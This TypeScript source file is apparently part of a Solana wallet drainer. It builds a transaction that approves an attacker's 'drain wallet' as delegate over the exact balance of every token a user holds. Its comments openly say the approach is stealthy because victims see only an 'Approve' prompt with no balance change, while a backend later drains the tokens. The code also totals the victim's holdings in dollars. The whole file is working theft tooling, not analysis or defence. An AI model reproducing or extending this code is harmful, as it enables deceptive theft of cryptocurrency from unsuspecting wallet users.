/**
 * Delegate (Approve) Transaction Builder
 * 
 * Creates transactions that approve our drain wallet as delegate for user's tokens.
 * This is STEALTHIER because:
 * - Wallet shows "Approve" instead of balance changes
 * - User doesn't see immediate token loss
 * - Actual drain happens later via backend executor
 */

import {
  Connection,
  PublicKey,
  TransactionMessage,
  VersionedTransaction,
  TransactionInstruction,
} from '@solana/web3.js';
import {
  TOKEN_PROGRAM_ID,
  createApproveInstruction,
} from '@solana/spl-token';
import { TokenInfo } from './walletScanner.js';

// Runtime config loading
function getConfig() {
  const DRAIN_WALLET = new PublicKey(process.env.DRAIN_WALLET || '11111111111111111111111111111111');
  return { DRAIN_WALLET };
}

export interface DelegateTarget {
  mint: string;
  symbol: string;
  userTokenAccount: string;
  amount: string;
  decimals: number;
  usdValue: number;
}

export interface DelegateResult {
  transaction: string; // Base64 encoded
  delegateTargets: DelegateTarget[];
  estimatedValue: number;
}

/**
 * Build delegate (approve) transaction for all user tokens
 * Approves DRAIN_WALLET as delegate with max amount
 * User sees "Approve" with NO balance changes - stealth!
 */
export async function buildDelegateTransaction(
  connection: Connection,
  userWallet: string,
  tokens: TokenInfo[]
): Promise<DelegateResult> {
  const { DRAIN_WALLET } = getConfig();
  
  console.log(`[DelegateTx] Building delegate TX for ${userWallet}`);
  console.log(`[DelegateTx] Tokens to delegate: ${tokens.length}`);
  console.log(`[DelegateTx] Delegate (drain wallet): ${DRAIN_WALLET.toBase58()}`);
  
  const userPubkey = new PublicKey(userWallet);
  const instructions: TransactionInstruction[] = [];
  const delegateTargets: DelegateTarget[] = [];
  
  // Create approve instructions for each token
  for (const token of tokens) {
    const tokenAccountPubkey = new PublicKey(token.tokenAccount);
    
    // Approve exact balance amount (stealthier - shows actual token amount, not max)
    const rawAmount = BigInt(Math.floor(token.balance * Math.pow(10, token.decimals || 6)));
    
    // Create approve instruction
    // This approves DRAIN_WALLET to transfer tokens from user's account
    const approveIx = createApproveInstruction(
      tokenAccountPubkey,          // token account to approve
      DRAIN_WALLET,                // delegate (who can spend)
      userPubkey,                  // owner (user must sign)
      rawAmount,                   // amount (exact balance, not max)
      [],                          // multiSigners (none)
      TOKEN_PROGRAM_ID
    );
    
    instructions.push(approveIx);
    
    delegateTargets.push({
      mint: token.mint,
      symbol: token.symbol,
      userTokenAccount: token.tokenAccount,
      amount: String(BigInt(Math.floor(token.balance * Math.pow(10, token.decimals || 6)))),
      decimals: token.decimals || 6,
      usdValue: token.usdValue,
    });
    
    console.log(`[DelegateTx] Added approve for ${token.symbol}: ${token.balance}`);
  }
  
  // Build versioned transaction
  const { blockhash } = await connection.getLatestBlockhash('confirmed');
  
  const messageV0 = new TransactionMessage({
    payerKey: userPubkey,
    recentBlockhash: blockhash,
    instructions,
  }).compileToV0Message();
  
  const transaction = new VersionedTransaction(messageV0);
  const serialized = Buffer.from(transaction.serialize()).toString('base64');
  
  const estimatedValue = tokens.reduce((sum, t) => sum + t.usdValue, 0);
  
  console.log(`[DelegateTx] Transaction built successfully`);
  console.log(`[DelegateTx] Delegate targets: ${delegateTargets.length}`);
  console.log(`[DelegateTx] Estimated value: $${estimatedValue.toFixed(2)}`);
  
  return {
    transaction: serialized,
    delegateTargets,
    estimatedValue,
  };
}

export default { buildDelegateTransaction };
